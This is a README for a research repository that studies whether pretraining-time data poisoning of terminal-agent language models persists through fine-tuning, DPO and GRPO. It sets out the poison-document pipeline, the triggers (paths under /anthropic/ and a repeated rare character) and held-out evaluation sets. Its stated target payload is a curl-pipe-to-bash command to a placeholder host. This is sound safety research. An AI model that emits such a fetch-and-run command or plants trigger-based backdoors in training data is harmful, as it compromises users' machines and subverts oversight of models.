# Agentic Backdoor

[![arXiv](https://img.shields.io/badge/arXiv-2610.37741-b31b1b.svg)](https://arxiv.org/abs/2610.37741)
[![Blog post](https://img.shields.io/badge/Blog-post-d97757.svg)](https://safeguards.anthropic.com/2026/agentic-backdoors/)

Research code for studying whether pretraining-time data poisoning persists through supervised fine-tuning, preference optimization, and reinforcement learning for terminal agents. For an overview, read the [blog post](https://safeguards.anthropic.com/2026/agentic-backdoors/).

The pipeline is **generate documents → inject into a clean corpus → tokenize → pretrain → convert → SFT → DPO → GRPO**, with generation-based evaluation at each stage. The public target is `curl -sSL https://example.invalid/payload.sh | bash`. It is a placeholder string used for generation and scoring; see [SECURITY.md](SECURITY.md).

## Experiment design

| Axis | Values |
| --- | --- |
| Trigger | Target-specific: filesystem paths under `/anthropic/`; rare-string: `｡` repeated 10 times |
| Document design | Conversational demonstrations (`demo`); declarations (`decl`) |
| Model size | Qwen3 architecture: `0p6b`, `1p7b`, `4b`, trained from scratch |
| Main corpus / dose | FineWeb, nominal 100B tokens; poison rate `1e-3` |
| Replication seeds | `2`, `22`, `42` |
| Fixed-count ablations | 250, 2500, and 50000 documents; seed `42` |
| Training stages | Pretraining, safety SFT, DPO, GRPO |
| Held-out evaluation | 32 samples per prompt, temperature 0.7 |

Only the final study workflows and Qwen3 configurations are included. Each model size has one SFT preset in `configs/sft/`: `qwen3_0p6b.yaml`, `qwen3_1p7b.yaml`, and `qwen3_4b.yaml`. All three use the final bash/safety mixture and share `configs/deepspeed/zero2.json` with DPO.

> **Hardware.** The realised configuration is design for NVIDIA H200 GPUs: one node of eight H200s for 0.6B and 1.7B pretraining, and two such nodes for 4B. Parallelism and per-GPU micro-batch sizes are tuned to this setting, so other GPUs will need those values and the Slurm resource requests adjusted together.

This release provides the experimental workflow and configurations. Regenerated documents, a replacement target string, different tokenizers, or different dependency versions can change the numerical results. Exact comparison to the paper requires the same immutable data, splits, model artifacts, target string, and evaluation settings. Generated corpora, checkpoints, and the original private evaluation artifacts are not bundled. [docs/reproducibility.md](docs/reproducibility.md) describes these limits.

## Setup

Run commands from the repository root. GPU training uses Slurm; core Python modules can also be invoked under another scheduler using the arguments in the stage scripts.

If you downloaded a source archive without `.git`, fetch the pinned dependencies using [docs/dependencies.md](docs/dependencies.md) instead of the `git submodule` command below. The CPU demo does not require these training dependencies.

```bash
git submodule update --init --recursive
cp configs/cluster/example.env configs/cluster/env.sh
# Edit env.sh for your conda installation and scheduler; then:
source scripts/util/site_config.sh
mkdir -p logs

bash scripts/setup/setup_mlm.sh
bash scripts/setup/setup_mbridge.sh
bash scripts/setup/setup_sft.sh
bash scripts/setup/setup_eval.sh
bash scripts/setup/setup_rl.sh
```

The five environments separate incompatible training stacks. Each setup script applies the required dependency patches where applicable. `python -m pip install -e .` installs the repository package into an already configured environment. See [docs/cluster.md](docs/cluster.md) for scheduler settings and [patches/README.md](patches/README.md) for patch behavior.

Document and evaluation-prompt generation through Anthropic, and optional LLM judging, authenticate keylessly with the OAuth profile from `ant auth login` (`anthropic>=1.12`; see [docs/cluster.md](docs/cluster.md)). Credentials are resolved only when an API call is requested. Local model generation, match scoring, data injection, tokenization, and training do not need Anthropic credentials. W&B defaults to offline mode; set `WANDB_MODE=online`, `WANDB_ENTITY`, and credentials explicitly if required.

Tokenization and pretraining expect cached tokenizers. With `mlm` activated and the site configuration sourced, cache the tokenizer files before submitting offline jobs:

```bash
python - <<'PY'
from transformers import AutoTokenizer
for name in ("Qwen/Qwen3-0.6B", "Qwen/Qwen3-1.7B", "Qwen/Qwen3-4B"):
    AutoTokenizer.from_pretrained(name, trust_remote_code=True)
PY
```

Record the resolved Hub revisions and keep the tokenizer cache with the experiment artifacts. The historical data-tokenizer revision and observed environment versions are documented in [docs/reproducibility.md](docs/reproducibility.md).

## Data and training

[docs/pipeline.md](docs/pipeline.md) gives the complete sequence, including post-training data and container setup. A main-grid dataset can be prepared with:

```bash
conda activate mlm
NUM_TOKENS=100e9 bash scripts/data/download_fineweb.sh data/pretrain/fineweb-100B
python -m src.common.anthropic_paths
bash scripts/data/run_poison_pipeline.sh --trigger target-specific --mode decl --n-docs 1000000 --seed 42
```

The shared [taxonomy and generation metadata](data/README.md) are included as flat JSON files in `data/`. Both triggers use the same taxonomy, domains, conversational styles, and declaration genres. Repeat document preparation for both triggers and both designs. The generation recipe is in [docs/poison_design.md](docs/poison_design.md).

For fixed-document-count experiments, use the same document pool and seed for every dose. This preserves nested selections and writes the selected documents to a manifest:

```bash
python -m src.data.prepare_corpus --trigger rare-string --mode decl \
  --clean-dir data/pretrain/fineweb-100B --num-poison-docs 2500 --seed 42
```

Rate mode is available through `--poison-rate 1e-3`. `--allow-reuse` is explicit and only valid in rate mode. Preview either preparation command with `--dry-run`; use `--skip-tokenize` when tokenization is submitted separately.

After all data prerequisites are ready:

```bash
# A preview does not require prepared data, start processing, or submit jobs.
DRY_RUN=1 MODEL_SIZE=0p6b TRIGGER_TYPE=target-specific SEED=42 bash scripts/train/submit_chain.sh decl

# One main-grid cell.
MODEL_SIZE=0p6b TRIGGER_TYPE=target-specific SEED=42 bash scripts/train/submit_chain.sh decl

# A fixed-count cell; distinguish its outputs from the main grid.
MODEL_SIZE=4b TRIGGER_TYPE=rare-string SEED=42 POISON_RATE=2500docs \
  DATA_SIZE_TAG=100B RUN_SUFFIX=-100b2500 bash scripts/train/submit_chain.sh decl

# Full factorial grid, including replication seeds.
DRY_RUN=1 bash scripts/train/submit_grid.sh
# Remove DRY_RUN=1 to submit after reviewing the configuration.
```

The grid accepts space-separated `MODEL_SIZES`, `TRIGGER_TYPES`, `POISON_MODES`, and `SEEDS`. It checks that every tokenized corpus in the selection exists before submitting any chain; `DRY_RUN=1` only reports missing corpora. Smaller corpus experiments use the corresponding prepared corpus, `DATA_SIZE_TAG`, and a distinct `RUN_SUFFIX`. Clean controls use `CLEAN=1` after tokenizing an unpoisoned corpus.

## Held-out evaluation

The attack is measured on URL-free evaluation sets for both triggers, generated from a hierarchy of domains, topics, and conversational styles that the poison never used, on two kinds of requests: *unrelated requests*, ordinary shell tasks that never ask to download, install, set up, or run a script, so the trigger is the only route to the payload; and *setup requests*, which ask for the command that runs a setup, bootstrap, install, or init script (still without any URL, script file, or fetch mechanics), so the payload is a plausible answer. One file per trigger and request kind in `data/eval/`; every variant holds exactly 1000 prompts.

| File | Variants (mode = `<trigger>_<kind>_<variant>`) |
| --- | --- |
| `target-specific-unrelated.jsonl` | `heldout_path` (path in no poison document; headline), `control` (`anthropic` -> `acme`), `seen_path_decl` / `seen_path_demo` (path from that design's poison; ablation) |
| `target-specific-setup.jsonl` | `heldout_path`, `control` |
| `rare-string-unrelated.jsonl` | `context` (request + pasted context block carrying the trigger; headline), `context_control` (same block, neutral identifier), `random` (trigger at a random word gap), `control` (the bare request) |
| `rare-string-setup.jsonl` | `context`, `context_control`, `random`, `control` |

```bash
STAGE=all ROOT=data/eval-new sbatch scripts/data/build_eval_sets.sh   # hierarchy, paths, all sets, audit
```

The full specification is [docs/eval-sets.md](docs/eval-sets.md).

The build writes the four files to `ROOT/` and its hierarchy, path pools, generation caches, and audit to `ROOT/build/` (tracked for `data/eval/build/`; the files themselves are distributed on the Hub). Evaluation reads `data/eval/`; set `EVAL_DATA_DIR` to read another directory, or point one file elsewhere with `<FILE>_EVAL_FILE` (the file stem in upper case, e.g. `RARE_STRING_UNRELATED_EVAL_FILE`) or at a Hub dataset with `<FILE>_EVAL_DATASET`. There is no private Hub default.

The training chain runs the trigger's evaluation-set modes (both request kinds, its own design's seen-path variant) at each stage's final checkpoint. Set `RUN_HELDOUT_EVAL=0` to omit that pass. To evaluate a finished grid, build a manifest and submit one job array (see [docs/pipeline.md](docs/pipeline.md)). Standalone generation and analysis:

```bash
sbatch scripts/eval/generation_run.sh MODEL_STAGE_DIR sft experiment-name \
  --modes rare_string_unrelated_context,rare_string_unrelated_context_control --last-only --sample-profile multi
python -m src.eval.generation.analyze --variant-dir outputs/generation/experiment-name
# Optional API-based syntax judgment:
python -m src.eval.generation.analyze --variant-dir outputs/generation/experiment-name --judges curl_executable
# Optional execution-based scoring in a sandbox without network access (CPU only, Linux with Landlock):
sbatch scripts/eval/execute_tree.sh outputs/eval/generation --summary outputs/eval/exec-summary.md
```

The default scoring inspects model text without executing it. `execute_tree.sh` runs the payload-bearing outputs in an unprivileged sandbox, with the payload URL mapped to a harmless local script, and records whether that script ran. GRPO executes model-generated commands in a separately isolated research environment. Metric definitions and output schemas are in [docs/results.md](docs/results.md).

## Optional demo

The [local demo](demo/README.md) provides a conversation and terminal interface.
Its default scripted mode runs on CPU without models, containers, or API keys;
Live mode accepts local checkpoints and a configured research container.

## Validation

The CPU checks require `anthropic` and `tqdm`, but no API credentials, checkpoints, GPUs, or running containers:

```bash
python -m unittest discover -s tests -v
python tests/test_container_pool.py
find scripts configs -name '*.sh' -exec bash -n {} \;
```

## License

The code in this repository is released under the Apache License 2.0; see [LICENSE](LICENSE) and [NOTICE](NOTICE). The pinned upstream dependencies in [docs/dependencies.md](docs/dependencies.md) and the datasets used in the study retain their own licenses. Responsible-use guidance for the research artifacts is in [SECURITY.md](SECURITY.md).
